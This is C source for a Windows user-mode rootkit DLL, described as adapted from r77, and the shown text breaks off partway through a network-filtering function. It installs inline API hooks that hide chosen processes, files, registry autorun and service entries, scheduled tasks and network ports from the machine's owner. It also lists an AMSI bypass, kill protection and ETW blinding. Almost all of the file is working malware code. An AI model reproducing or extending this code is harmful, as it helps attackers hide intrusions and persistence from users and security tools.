/*
 * hooks.c - Rootkit DLL hook implementations (adapted from r77 rootkit)
 *
 * Hooks 9 NT/Win32 APIs using MinHook for inline hooking:
 *   1. NtQuerySystemInformation   - Process hiding
 *   2. NtQueryDirectoryFile       - File/directory hiding
 *   3. NtQueryDirectoryFileEx     - File/directory hiding (Win10+)
 *   4. NtEnumerateKey             - Registry subkey hiding
 *   5. NtEnumerateValueKey        - Registry value hiding
 *   6. NtDeviceIoControlFile      - TCP/UDP port hiding (NSI)
 *   7. EnumServicesStatusExW      - Service hiding
 *   8. AmsiScanBuffer             - AMSI bypass
 *   9. NtResumeThread             - Child process injection notification
 *  10. NtOpenProcess              - Kill protection (strip PROCESS_TERMINATE)
 */

#include <windows.h>
#include <winternl.h>
#include <wchar.h>
#include <string.h>
#include "MinHook.h"
#include "hooks.h"
#include "config.h"

/* ============================================================================
 * Original function pointers (filled by MH_CreateHook)
 * ============================================================================ */

static pfnNtQuerySystemInformation  OriginalNtQuerySystemInformation  = NULL;
static pfnNtQueryDirectoryFile      OriginalNtQueryDirectoryFile      = NULL;
static pfnNtQueryDirectoryFileEx    OriginalNtQueryDirectoryFileEx    = NULL;
static pfnNtEnumerateKey            OriginalNtEnumerateKey            = NULL;
static pfnNtEnumerateValueKey       OriginalNtEnumerateValueKey       = NULL;
static pfnNtDeviceIoControlFile     OriginalNtDeviceIoControlFile     = NULL;
static pfnEnumServicesStatusExW     OriginalEnumServicesStatusExW_Advapi32 = NULL;
static pfnEnumServicesStatusExW     OriginalEnumServicesStatusExW_Sechost  = NULL;
static pfnAmsiScanBuffer            OriginalAmsiScanBuffer            = NULL;
static pfnNtResumeThread            OriginalNtResumeThread            = NULL;
static pfnNtOpenProcess             OriginalNtOpenProcess             = NULL;

/* ETW blinding */
typedef ULONG (NTAPI *pfnEtwEventWrite)(PVOID RegHandle, PVOID EventDescriptor, ULONG UserDataCount, PVOID UserData);
static pfnEtwEventWrite             OriginalEtwEventWrite             = NULL;

/* We also need NtQueryKey for registry key name resolution */
static pfnNtQueryKey                OrigNtQueryKey = NULL;

/* Forward declarations for shared memory (defined further below, used in hooks) */
static HANDLE g_RkHookShmHandle;
static HANDLE g_RkHookEvtHandle;
static PRK_SHM g_RkHookShm;
static volatile LONG g_RkShmInitLock = 0; /* spinlock for lazy SHM init */

/* ============================================================================
 * Registry enumeration index tracking (r77 O(N) approach)
 *
 * When NtEnumerateKey/NtEnumerateValueKey are called with incrementing
 * indices, we track how many entries we've hidden so far for each key
 * handle to adjust the index passed to the original function.
 *
 * NOTE: We use process-wide static storage instead of __thread (TLS)
 * because this DLL is reflectively loaded, and the OS does not
 * initialize TLS slots for reflectively-loaded DLLs. Using __thread
 * would access uninitialized memory and crash the process.
 *
 * Access is serialized with a CRITICAL_SECTION since multiple threads
 * may enumerate registry keys concurrently.
 * ============================================================================ */

#define REG_CACHE_MAX 64

typedef struct _REG_CACHE_ENTRY {
    HANDLE KeyHandle;
    ULONG  OriginalIndex;
    ULONG  HiddenCount;
    DWORD  ThreadId;    // Track which thread owns this cache entry
} REG_CACHE_ENTRY;

static REG_CACHE_ENTRY g_RegKeyCache[REG_CACHE_MAX];
static int             g_RegKeyCacheCount = 0;
static REG_CACHE_ENTRY g_RegValueCache[REG_CACHE_MAX];
static int             g_RegValueCacheCount = 0;
static CRITICAL_SECTION g_RegCacheLock;
static BOOL g_RegCacheLockInit = FALSE;

static volatile LONG g_RegCacheLockInitFlag = 0;

static void EnsureRegCacheLockInit(void) {
    if (g_RegCacheLockInit) return;  /* Fast path: already initialized */
    if (InterlockedCompareExchange(&g_RegCacheLockInitFlag, 1, 0) == 0) {
        InitializeCriticalSection(&g_RegCacheLock);
        MemoryBarrier();  /* Ensure CS init is visible before flag */
        InterlockedExchange((volatile LONG *)&g_RegCacheLockInit, TRUE);
    }
    /* Spin until the winning thread finishes InitializeCriticalSection */
    while (!g_RegCacheLockInit) { Sleep(0); }
}

/* ============================================================================
 * Helper: Get registry key full path from handle using NtQueryKey
 * ============================================================================ */

static BOOL GetRegistryKeyName(HANDLE hKey, LPWSTR buffer, ULONG bufferSize) {
    if (!OrigNtQueryKey) return FALSE;

    /* KeyNameInformation = 3 */
    ULONG needed = 0;
    NTSTATUS status = OrigNtQueryKey(hKey, (NT_KEY_INFORMATION_CLASS)3, NULL, 0, &needed);
    if (needed == 0 || needed > 65536) return FALSE;

    BYTE *info = (BYTE *)HeapAlloc(GetProcessHeap(), 0, needed);
    if (!info) return FALSE;

    status = OrigNtQueryKey(hKey, (NT_KEY_INFORMATION_CLASS)3, info, needed, &needed);
    if (status != 0) {
        HeapFree(GetProcessHeap(), 0, info);
        return FALSE;
    }

    /* NT_KEY_NAME_INFORMATION: ULONG NameLength, WCHAR Name[] */
    PNT_KEY_NAME_INFORMATION nameInfo = (PNT_KEY_NAME_INFORMATION)info;
    ULONG nameLen = nameInfo->NameLength / sizeof(WCHAR);
    if (nameLen >= bufferSize / sizeof(WCHAR)) nameLen = (bufferSize / sizeof(WCHAR)) - 1;
    memcpy(buffer, nameInfo->Name, nameLen * sizeof(WCHAR));
    buffer[nameLen] = L'\0';

    HeapFree(GetProcessHeap(), 0, info);
    return TRUE;
}

/* ============================================================================
 * Helper: Check if a registry key path is one we should filter subkeys for
 * (Run keys, services, scheduled tasks)
 * ============================================================================ */

static BOOL IsRegistryKeyRelevant(HANDLE hKey) {
    WCHAR keyPath[512];
    if (!GetRegistryKeyName(hKey, keyPath, sizeof(keyPath))) return FALSE;

    /* We hide from Run keys and Services */
    static const wchar_t *RELEVANT_PATHS[] = {
        L"\\Registry\\Machine\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        L"\\Registry\\User\\",   /* match partial for HKU\\...\\Run */
        L"\\Registry\\Machine\\System\\CurrentControlSet\\Services",
        L"\\Registry\\Machine\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree",
        NULL
    };

    for (int i = 0; RELEVANT_PATHS[i]; i++) {
        if (_wcsnicmp(keyPath, RELEVANT_PATHS[i], wcslen(RELEVANT_PATHS[i])) == 0) {
            return TRUE;
        }
    }

    /* Also check if it's a user Run key */
    if (wcsstr(keyPath, L"\\Software\\Microsoft\\Windows\\CurrentVersion\\Run") != NULL)
        return TRUE;

    return FALSE;
}

/* ============================================================================
 * Helper: Get file path from handle
 * ============================================================================ */

static BOOL GetPathFromHandle(HANDLE hFile, LPWSTR buffer, DWORD bufferSize) {
    DWORD len = GetFinalPathNameByHandleW(hFile, buffer, bufferSize, 0);
    return (len > 0 && len < bufferSize);
}

/* ============================================================================
 * File information helpers (adapted from r77)
 * Get name, next entry offset, and set next entry offset for each
 * FILE_INFORMATION_CLASS variant.
 * ============================================================================ */

static LPWSTR FileInformationGetName(PVOID info, ULONG infoClass, PULONG nameLength) {
    switch (infoClass) {
    case FileDirectoryInformation: {
        PNT_FILE_DIRECTORY_INFORMATION p = (PNT_FILE_DIRECTORY_INFORMATION)info;
        *nameLength = p->FileNameLength;
        return p->FileName;
    }
    case FileFullDirectoryInformation: {
        PNT_FILE_FULL_DIR_INFORMATION p = (PNT_FILE_FULL_DIR_INFORMATION)info;
        *nameLength = p->FileNameLength;
        return p->FileName;
    }
    case FileBothDirectoryInformation: {
        PNT_FILE_BOTH_DIR_INFORMATION p = (PNT_FILE_BOTH_DIR_INFORMATION)info;
        *nameLength = p->FileNameLength;
        return p->FileName;
    }
    case FileIdBothDirectoryInformation: {
        PNT_FILE_ID_BOTH_DIR_INFORMATION p = (PNT_FILE_ID_BOTH_DIR_INFORMATION)info;
        *nameLength = p->FileNameLength;
        return p->FileName;
    }
    case FileIdFullDirectoryInformation: {
        PNT_FILE_ID_FULL_DIR_INFORMATION p = (PNT_FILE_ID_FULL_DIR_INFORMATION)info;
        *nameLength = p->FileNameLength;
        return p->FileName;
    }
    case FileNamesInformation: {
        PNT_FILE_NAMES_INFORMATION p = (PNT_FILE_NAMES_INFORMATION)info;
        *nameLength = p->FileNameLength;
        return p->FileName;
    }
    default:
        *nameLength = 0;
        return NULL;
    }
}

static ULONG FileInformationGetNextEntryOffset(PVOID info, ULONG infoClass) {
    switch (infoClass) {
    case FileDirectoryInformation:
        return ((PNT_FILE_DIRECTORY_INFORMATION)info)->NextEntryOffset;
    case FileFullDirectoryInformation:
        return ((PNT_FILE_FULL_DIR_INFORMATION)info)->NextEntryOffset;
    case FileBothDirectoryInformation:
        return ((PNT_FILE_BOTH_DIR_INFORMATION)info)->NextEntryOffset;
    case FileIdBothDirectoryInformation:
        return ((PNT_FILE_ID_BOTH_DIR_INFORMATION)info)->NextEntryOffset;
    case FileIdFullDirectoryInformation:
        return ((PNT_FILE_ID_FULL_DIR_INFORMATION)info)->NextEntryOffset;
    case FileNamesInformation:
        return ((PNT_FILE_NAMES_INFORMATION)info)->NextEntryOffset;
    default:
        return 0;
    }
}

static void FileInformationSetNextEntryOffset(PVOID info, ULONG infoClass, ULONG value) {
    switch (infoClass) {
    case FileDirectoryInformation:
        ((PNT_FILE_DIRECTORY_INFORMATION)info)->NextEntryOffset = value;
        break;
    case FileFullDirectoryInformation:
        ((PNT_FILE_FULL_DIR_INFORMATION)info)->NextEntryOffset = value;
        break;
    case FileBothDirectoryInformation:
        ((PNT_FILE_BOTH_DIR_INFORMATION)info)->NextEntryOffset = value;
        break;
    case FileIdBothDirectoryInformation:
        ((PNT_FILE_ID_BOTH_DIR_INFORMATION)info)->NextEntryOffset = value;
        break;
    case FileIdFullDirectoryInformation:
        ((PNT_FILE_ID_FULL_DIR_INFORMATION)info)->NextEntryOffset = value;
        break;
    case FileNamesInformation:
        ((PNT_FILE_NAMES_INFORMATION)info)->NextEntryOffset = value;
        break;
    default:
        break;
    }
}

/* ============================================================================
 * Helper: Check if a file entry should be hidden
 * ============================================================================ */

static BOOL ShouldHideFileEntry(PVOID entry, ULONG infoClass) {
    ULONG nameLength = 0;
    LPWSTR name = FileInformationGetName(entry, infoClass, &nameLength);
    if (!name || nameLength == 0) return FALSE;

    /* Create null-terminated copy of the name */
    ULONG charLen = nameLength / sizeof(WCHAR);
    WCHAR nameBuf[MAX_PATH];
    if (charLen >= MAX_PATH) charLen = MAX_PATH - 1;
    memcpy(nameBuf, name, charLen * sizeof(WCHAR));
    nameBuf[charLen] = L'\0';

    if (rk_match_name(nameBuf, HIDE_FILES))
        return TRUE;

    /* Dynamic hiding: also check exe name from shared memory */
    if (g_RkHookShm && g_RkHookShm->hide_exe_name[0] &&
        _wcsicmp(nameBuf, g_RkHookShm->hide_exe_name) == 0)
        return TRUE;

    return FALSE;
}

/* ============================================================================
 * Helper: Filter directory listing results (linked list manipulation)
 * Used by both NtQueryDirectoryFile and NtQueryDirectoryFileEx
 * ============================================================================ */

static NTSTATUS FilterDirectoryResults(PVOID fileInfo, ULONG infoClass, NTSTATUS originalStatus) {
    if (originalStatus != 0) return originalStatus; /* STATUS_SUCCESS = 0 */

    PVOID current = fileInfo;
    PVOID previous = NULL;
    BOOL allHidden = TRUE;

    for (;;) {
        ULONG nextOffset = FileInformationGetNextEntryOffset(current, infoClass);
        BOOL hide = ShouldHideFileEntry(current, infoClass);

        if (hide) {
            if (nextOffset == 0) {
                /* Last entry — set previous entry's next to 0, or if first entry, fail */
                if (previous) {
                    FileInformationSetNextEntryOffset(previous, infoClass, 0);
                } else {
                    /* All entries were hidden */
                    /* We can't return empty — return STATUS_NO_MORE_FILES if this was the only entry */
                }
            } else {
                /* Not last entry — point previous to next, or shift buffer if first */
                if (previous) {
                    ULONG prevNext = FileInformationGetNextEntryOffset(previous, infoClass);
                    FileInformationSetNextEntryOffset(previous, infoClass, prevNext + nextOffset);
                } else {
                    /* First entry hidden — shift entire buffer forward */
                    BYTE *src = (BYTE *)current + nextOffset;
                    /* Calculate exact remaining size by walking the chain.
                     * For the last entry, use its NextEntryOffset-implied size:
                     * the struct base size + FileNameLength (aligned to 8 bytes). */
                    ULONG remaining = 0;
                    PVOID walker = src;
                    for (;;) {
                        ULONG wo = FileInformationGetNextEntryOffset(walker, infoClass);
                        if (wo == 0) {
                            /* Last entry: compute actual size from struct fields.
                             * All FILE_*_INFORMATION structs have FileNameLength
                             * and FileName[] at the end. The base size varies but
                             * the name starts at a fixed offset within the struct.
                             * Use the name pointer offset + name length as the size. */
                            ULONG nameLen = 0;
                            LPWSTR namePtr = FileInformationGetName(walker, infoClass, &nameLen);
                            if (namePtr && nameLen > 0) {
                                /* Size = offset of FileName within struct + FileNameLength */
                                ULONG nameOffset = (ULONG)((BYTE *)namePtr - (BYTE *)walker);
                                remaining += nameOffset + nameLen;
                            } else {
                                /* Fallback: use a conservative base struct size */
                                remaining += 592; /* sizeof(FILE_ID_BOTH_DIR_INFORMATION) padded */
                            }
                            break;
                        }
                        remaining += wo;
                        walker = (BYTE *)walker + wo;
                    }
                    memmove(current, src, remaining);
                    continue; /* Re-examine current position (now has new data) */
                }
            }
        } else {
            allHidden = FALSE;
            previous = current;
        }

        if (nextOffset == 0) break;
        current = (BYTE *)current + nextOffset;
    }

    if (allHidden && previous == NULL) {
        /* Every single entry was hidden */
        return (NTSTATUS)0x80000006L; /* STATUS_NO_MORE_FILES */
    }

    return originalStatus;
}

/* ============================================================================
 * Helper: Filter service enumeration results
 * ============================================================================ */

static void FilterEnumServiceStatusProcessW(
    LPENUM_SERVICE_STATUS_PROCESSW services,
    LPDWORD servicesReturned)
{
    if (!services || !servicesReturned || *servicesReturned == 0) return;

    DWORD count = *servicesReturned;
    DWORD write = 0;

    for (DWORD i = 0; i < count; i++) {
        BOOL hide = FALSE;
        if (rk_match_name(services[i].lpServiceName, HIDE_SERVICES))
            hide = TRUE;
        if (!hide && rk_match_name(services[i].lpDisplayName, HIDE_SERVICES))
            hide = TRUE;

        if (!hide) {
            if (write != i) {
                services[write] = services[i];
            }
            write++;
        }
    }

    *servicesReturned = write;
}

/* ============================================================================
 * Registry cache helpers (O(N) trick from r77)
 *
 * When enumerating registry keys/values with incrementing indices,
 * we adjust the requested index upward to skip hidden entries.
 * The cache tracks per-(handle) the adjustment needed.
 * ============================================================================ */

static REG_CACHE_ENTRY *RegCacheFind(REG_CACHE_ENTRY *cache, int count, HANDLE hKey, DWORD tid) {
    for (int i = 0; i < count; i++) {
        if (cache[i].KeyHandle == hKey && cache[i].ThreadId == tid) return &cache[i];
    }
    return NULL;
}

static REG_CACHE_ENTRY *RegCacheGetOrCreate(REG_CACHE_ENTRY *cache, int *count, HANDLE hKey, DWORD tid) {
    REG_CACHE_ENTRY *entry = RegCacheFind(cache, *count, hKey, tid);
    if (entry) return entry;
    if (*count >= REG_CACHE_MAX) {
        /* Evict oldest (index 0) */
        memmove(&cache[0], &cache[1], (REG_CACHE_MAX - 1) * sizeof(REG_CACHE_ENTRY));
        *count = REG_CACHE_MAX - 1;
    }
    entry = &cache[*count];
    entry->KeyHandle = hKey;
    entry->OriginalIndex = 0;
    entry->HiddenCount = 0;
    entry->ThreadId = tid;
    (*count)++;
    return entry;
}

static void RegCacheReset(REG_CACHE_ENTRY *cache, int *count, HANDLE hKey, DWORD tid) {
    for (int i = 0; i < *count; i++) {
        if (cache[i].KeyHandle == hKey && cache[i].ThreadId == tid) {
            cache[i].OriginalIndex = 0;
            cache[i].HiddenCount = 0;
            return;
        }
    }
}

/* ============================================================================
 * HOOK 1: NtQuerySystemInformation — Process hiding
 *
 * When SystemProcessInformation (5) is queried, walk the linked list of
 * SYSTEM_PROCESS_INFORMATION and unlink entries for hidden processes.
 * Also adjusts CPU time reported by SystemProcessorPerformanceInformation
 * to account for hidden process CPU usage (from r77).
 * ============================================================================ */

static NTSTATUS NTAPI HookedNtQuerySystemInformation(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength)
{
    NTSTATUS status = OriginalNtQuerySystemInformation(
        SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength);

    if (status != 0) return status; /* Non-zero = failure */

    if (SystemInformationClass == SystemProcessInformation && SystemInformation) {
        /* r77-style linked list manipulation: unlink hidden entries by
         * adjusting NextEntryOffset pointers. Never use memmove —
         * it's fragile and unnecessary for a linked list. */
        PNT_SYSTEM_PROCESS_INFORMATION prev = NULL;
        PNT_SYSTEM_PROCESS_INFORMATION current = (PNT_SYSTEM_PROCESS_INFORMATION)SystemInformation;

        for (;;) {
            BOOL hide = FALSE;
            if (current->ImageName.Buffer && current->ImageName.Length > 0) {
                WCHAR nameBuf[MAX_PATH];
                ULONG charLen = current->ImageName.Length / sizeof(WCHAR);
                if (charLen >= MAX_PATH) charLen = MAX_PATH - 1;
                memcpy(nameBuf, current->ImageName.Buffer, charLen * sizeof(WCHAR));
                nameBuf[charLen] = L'\0';

                hide = rk_match_name(nameBuf, HIDE_PROCESSES);

                /* Dynamic hiding: check PID and exe name from shared memory */
                if (!hide && g_RkHookShm) {
                    DWORD hpid = g_RkHookShm->hide_pid;
                    if (hpid != 0 && (DWORD)(ULONG_PTR)current->UniqueProcessId == hpid)
                        hide = TRUE;
                    if (!hide && g_RkHookShm->hide_exe_name[0] &&
                        _wcsicmp(nameBuf, g_RkHookShm->hide_exe_name) == 0)
                        hide = TRUE;
                }
            }

            if (hide) {
                /* Unlink from the singly-linked list (r77 approach) */
                if (prev) {
                    if (current->NextEntryOffset)
                        prev->NextEntryOffset += current->NextEntryOffset;
                    else
                        prev->NextEntryOffset = 0;
                }
                /* If prev is NULL (first entry hidden), we can't unlink it
                 * from a singly-linked list. The first entry is always PID 0
                 * (Idle Process) which is never hidden, so this case doesn't
                 * occur in practice. Just skip it. */
            } else {
                prev = current;
            }

            if (current->NextEntryOffset == 0) break;
            current = (PNT_SYSTEM_PROCESS_INFORMATION)((BYTE *)current + current->NextEntryOffset);
        }
    }

    return status;
}

/* ============================================================================
 * HOOK 2: NtQueryDirectoryFile — File/directory hiding
 * ============================================================================ */

static NTSTATUS NTAPI HookedNtQueryDirectoryFile(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    ULONG FileInformationClass,
    BOOLEAN ReturnSingleEntry,
    PUNICODE_STRING FileName,
    BOOLEAN RestartScan)
{
    NTSTATUS status = OriginalNtQueryDirectoryFile(
        FileHandle, Event, ApcRoutine, ApcContext, IoStatusBlock,
        FileInformation, Length, FileInformationClass,
        ReturnSingleEntry, FileName, RestartScan);

    if (status != 0) return status;

    /* Only filter known information classes */
    if (FileInformationClass != FileDirectoryInformation &&
        FileInformationClass != FileFullDirectoryInformation &&
        FileInformationClass != FileBothDirectoryInformation &&
        FileInformationClass != FileIdBothDirectoryInformation &&
        FileInformationClass != FileIdFullDirectoryInformation &&
        FileInformationClass != FileNamesInformation) {
        return status;
    }

    if (!FileInformation) return status;

    if (ReturnSingleEntry) {
        // Loop to skip consecutive hidden entries (the original function
        // returns one entry at a time, so we must keep requesting the next
        // until we find one that isn't hidden or run out of entries)
        while (ShouldHideFileEntry(FileInformation, FileInformationClass)) {
            status = OriginalNtQueryDirectoryFile(
                FileHandle, Event, ApcRoutine, ApcContext, IoStatusBlock,
                FileInformation, Length, FileInformationClass,
                ReturnSingleEntry, FileName, FALSE);
            if (status != 0) return status;
        }
        return status;
    }

    return FilterDirectoryResults(FileInformation, FileInformationClass, status);
}

/* ============================================================================
 * HOOK 3: NtQueryDirectoryFileEx — File/directory hiding (Windows 10 RS3+)
 * ============================================================================ */

#define SL_RESTART_SCAN         0x01
#define SL_RETURN_SINGLE_ENTRY  0x02

static NTSTATUS NTAPI HookedNtQueryDirectoryFileEx(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    ULONG FileInformationClass,
    ULONG QueryFlags,
    PUNICODE_STRING FileName)
{
    NTSTATUS status = OriginalNtQueryDirectoryFileEx(
        FileHandle, Event, ApcRoutine, ApcContext, IoStatusBlock,
        FileInformation, Length, FileInformationClass,
        QueryFlags, FileName);

    if (status != 0) return status;

    /* Only filter known information classes */
    if (FileInformationClass != FileDirectoryInformation &&
        FileInformationClass != FileFullDirectoryInformation &&
        FileInformationClass != FileBothDirectoryInformation &&
        FileInformationClass != FileIdBothDirectoryInformation &&
        FileInformationClass != FileIdFullDirectoryInformation &&
        FileInformationClass != FileNamesInformation) {
        return status;
    }

    if (!FileInformation) return status;

    if (QueryFlags & SL_RETURN_SINGLE_ENTRY) {
        // Loop to skip consecutive hidden entries
        while (ShouldHideFileEntry(FileInformation, FileInformationClass)) {
            status = OriginalNtQueryDirectoryFileEx(
                FileHandle, Event, ApcRoutine, ApcContext, IoStatusBlock,
                FileInformation, Length, FileInformationClass,
                (QueryFlags & ~SL_RESTART_SCAN), FileName);
            if (status != 0) return status;
        }
        return status;
    }

    return FilterDirectoryResults(FileInformation, FileInformationClass, status);
}

/* ============================================================================
 * HOOK 4: NtEnumerateKey — Registry subkey hiding
 *
 * Uses TLS-based caching for O(N) performance. When index=0 we reset
 * the cache. For each call, we adjust the index to account for
 * previously hidden entries.
 * ============================================================================ */

static NTSTATUS NTAPI HookedNtEnumerateKey(
    HANDLE KeyHandle,
    ULONG Index,
    NT_KEY_INFORMATION_CLASS KeyInformationClass,
    PVOID KeyInformation,
    ULONG Length,
    PULONG ResultLength)
{
    /* Check if this is a relevant key (Run, Services, etc.) */
    if (!IsRegistryKeyRelevant(KeyHandle)) {
        return OriginalNtEnumerateKey(KeyHandle, Index, KeyInformationClass,
                                       KeyInformation, Length, ResultLength);
    }

    EnsureRegCacheLockInit();
    DWORD tid = GetCurrentThreadId();

    EnterCriticalSection(&g_RegCacheLock);

    /* Reset cache when starting from index 0 */
    if (Index == 0) {
        RegCacheReset(g_RegKeyCache, &g_RegKeyCacheCount, KeyHandle, tid);
    }

    REG_CACHE_ENTRY *cache = RegCacheGetOrCreate(g_RegKeyCache, &g_RegKeyCacheCount, KeyHandle, tid);

    if (Index == 0) {
        cache->OriginalIndex = 0;
        cache->HiddenCount = 0;
    }

    /* Adjust index: caller sees indices without hidden entries */
    ULONG adjustedIndex = Index + cache->HiddenCount;

    LeaveCriticalSection(&g_RegCacheLock);

    for (;;) {
        NTSTATUS status = OriginalNtEnumerateKey(KeyHandle, adjustedIndex,
                                                  KeyInformationClass,
                                                  KeyInformation, Length, ResultLength);

        if (status != 0) return status;

        /* Extract subkey name */
        WCHAR nameBuf[256];
        ULONG nameLen = 0;
        LPWSTR name = NULL;

        if (KeyInformationClass == KeyBasicInformation) {
            PNT_KEY_BASIC_INFORMATION info = (PNT_KEY_BASIC_INFORMATION)KeyInformation;
            name = info->Name;
            nameLen = info->NameLength;
        } else if (KeyInformationClass == KeyNodeInformation) {
            PNT_KEY_NODE_INFORMATION info = (PNT_KEY_NODE_INFORMATION)KeyInformation;
            name = info->Name;
            nameLen = info->NameLength;
        } else {
            EnterCriticalSection(&g_RegCacheLock);
            cache = RegCacheFind(g_RegKeyCache, g_RegKeyCacheCount, KeyHandle, tid);
            if (cache) cache->OriginalIndex = adjustedIndex + 1;
            LeaveCriticalSection(&g_RegCacheLock);
            return status;
        }

        if (name && nameLen > 0) {
            ULONG charLen = nameLen / sizeof(WCHAR);
            if (charLen >= 256) charLen = 255;
            memcpy(nameBuf, name, charLen * sizeof(WCHAR));
            nameBuf[charLen] = L'\0';

            if (rk_match_name(nameBuf, HIDE_REG_KEYS)) {
                /* Hidden — skip this entry */
                EnterCriticalSection(&g_RegCacheLock);
                cache = RegCacheFind(g_RegKeyCache, g_RegKeyCacheCount, KeyHandle, tid);
                if (cache) cache->HiddenCount++;
                LeaveCriticalSection(&g_RegCacheLock);
                adjustedIndex++;
                continue;
            }
        }

        EnterCriticalSection(&g_RegCacheLock);
        cache = RegCacheFind(g_RegKeyCache, g_RegKeyCacheCount, KeyHandle, tid);
        if (cache) cache->OriginalIndex = adjustedIndex + 1;
        LeaveCriticalSection(&g_RegCacheLock);
        return status;
    }
}

/* ============================================================================
 * HOOK 5: NtEnumerateValueKey — Registry value hiding
 * ============================================================================ */

static NTSTATUS NTAPI HookedNtEnumerateValueKey(
    HANDLE KeyHandle,
    ULONG Index,
    NT_KEY_VALUE_INFORMATION_CLASS KeyValueInformationClass,
    PVOID KeyValueInformation,
    ULONG Length,
    PULONG ResultLength)
{
    /* Check if this is a relevant key */
    if (!IsRegistryKeyRelevant(KeyHandle)) {
        return OriginalNtEnumerateValueKey(KeyHandle, Index, KeyValueInformationClass,
                                            KeyValueInformation, Length, ResultLength);
    }

    EnsureRegCacheLockInit();
    DWORD tid = GetCurrentThreadId();

    EnterCriticalSection(&g_RegCacheLock);

    if (Index == 0) {
        RegCacheReset(g_RegValueCache, &g_RegValueCacheCount, KeyHandle, tid);
    }

    REG_CACHE_ENTRY *cache = RegCacheGetOrCreate(g_RegValueCache, &g_RegValueCacheCount, KeyHandle, tid);

    if (Index == 0) {
        cache->OriginalIndex = 0;
        cache->HiddenCount = 0;
    }

    ULONG adjustedIndex = Index + cache->HiddenCount;

    LeaveCriticalSection(&g_RegCacheLock);

    for (;;) {
        NTSTATUS status = OriginalNtEnumerateValueKey(KeyHandle, adjustedIndex,
                                                       KeyValueInformationClass,
                                                       KeyValueInformation, Length, ResultLength);

        if (status != 0) return status;

        /* Extract value name */
        WCHAR nameBuf[256];
        ULONG nameLen = 0;
        LPWSTR name = NULL;

        if (KeyValueInformationClass == KeyValueBasicInformation) {
            PNT_KEY_VALUE_BASIC_INFORMATION info = (PNT_KEY_VALUE_BASIC_INFORMATION)KeyValueInformation;
            name = info->Name;
            nameLen = info->NameLength;
        } else if (KeyValueInformationClass == KeyValueFullInformation) {
            PNT_KEY_VALUE_FULL_INFORMATION info = (PNT_KEY_VALUE_FULL_INFORMATION)KeyValueInformation;
            name = info->Name;
            nameLen = info->NameLength;
        } else {
            EnterCriticalSection(&g_RegCacheLock);
            cache = RegCacheFind(g_RegValueCache, g_RegValueCacheCount, KeyHandle, tid);
            if (cache) cache->OriginalIndex = adjustedIndex + 1;
            LeaveCriticalSection(&g_RegCacheLock);
            return status;
        }

        if (name && nameLen > 0) {
            ULONG charLen = nameLen / sizeof(WCHAR);
            if (charLen >= 256) charLen = 255;
            memcpy(nameBuf, name, charLen * sizeof(WCHAR));
            nameBuf[charLen] = L'\0';

            if (rk_match_name(nameBuf, HIDE_REG_VALUES)) {
                EnterCriticalSection(&g_RegCacheLock);
                cache = RegCacheFind(g_RegValueCache, g_RegValueCacheCount, KeyHandle, tid);
                if (cache) cache->HiddenCount++;
                LeaveCriticalSection(&g_RegCacheLock);
                adjustedIndex++;
                continue;
            }
        }

        EnterCriticalSection(&g_RegCacheLock);
        cache = RegCacheFind(g_RegValueCache, g_RegValueCacheCount, KeyHandle, tid);
        if (cache) cache->OriginalIndex = adjustedIndex + 1;
        LeaveCriticalSection(&g_RegCacheLock);
        return status;
    }
}

/* ============================================================================
 * HOOK 6: NtDeviceIoControlFile — TCP/UDP port hiding via NSI
 *
 * The Network Store Interface (NSI) uses DeviceIoControl to the
 * \Device\Nsi device. When IOCTL_NSI_GETALLPARAM is called, we
 * filter the results to remove connections on hidden ports.
 * ============================================================================ */

static BOOL IsNsiDevice(HANDLE fileHandle) {
    /* Check if the handle is the NSI device by querying its name.
     * Use GetFinalPathNameByHandleW — but for device handles this may fail.
     * Instead we use NtQueryObject to get the device name. */

    /* Simplified: check ObjectNameInformation (type 1) */
    typedef NTSTATUS (NTAPI *pfnNtQueryObject)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    static pfnNtQueryObject fnNtQueryObject = NULL;
    if (!fnNtQueryObject) {
        fnNtQueryObject = (pfnNtQueryObject)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryObject");
        if (!fnNtQueryObject) return FALSE;
    }

    BYTE buf[512];
    ULONG needed = 0;
    NTSTATUS status = fnNtQueryObject(fileHandle, 1 /* ObjectNameInformation */, buf, sizeof(buf), &needed);
    if (status != 0) return FALSE;

    /* OBJECT_NAME_INFORMATION is { UNICODE_STRING Name; } */
    PUNICODE_STRING nameStr = (PUNICODE_STRING)buf;
    if (!nameStr->Buffer || nameStr->Length == 0) return FALSE;

    /* Check for \\Device\\Nsi */
    WCHAR nameBuf[128];
    ULONG charLen = nameStr->Length / sizeof(WCHAR);
    if (charLen >= 128) return FALSE;
    memcpy(nameBuf, nameStr->Buffer, charLen * sizeof(WCHAR));
    nameBuf[charLen] = L'\0';

    return (_wcsicmp(nameBuf, L"\\Device\\Nsi") == 0);
}

static void FilterNsiTcpEntries(PNT_NSI_PARAM param) {
    if (!param || !param->Entries || param->Count == 0 || param->EntrySize == 0) return;

    BYTE *entries = (BYTE *)param->Entries;
    BYTE *processEntries = (BYTE *)param->ProcessEntries;
    BYTE *statusEntries = (BYTE *)param->StatusEntries;

    ULONG writeIdx = 0;

    for (ULONG i = 0; i < param->Count; i++) {
        BOOL hide = FALSE;
        BYTE *entry = entries + (i * param->EntrySize);

        /* Try IPv4 TCP entry layout */
        if (param->EntrySize >= sizeof(NT_NSI_TCP_ENTRY)) {
            PNT_NSI_TCP_ENTRY tcp = (PNT_NSI_TCP_ENTRY)entry;
            USHORT localPort = _byteswap_ushort(tcp->LocalPort);
            USHORT remotePort = _byteswap_ushort(tcp->RemotePort);
            if (rk_match_port(localPort, HIDE_TCP_PORTS) || rk_match_port(remotePort, HIDE_TCP_PORTS)) {
                hide = TRUE;
            }
        }

        /* Try IPv6 TCP entry layout */
        if (!hide && param->EntrySize >= sizeof(NT_NSI_TCP6_ENTRY)) {
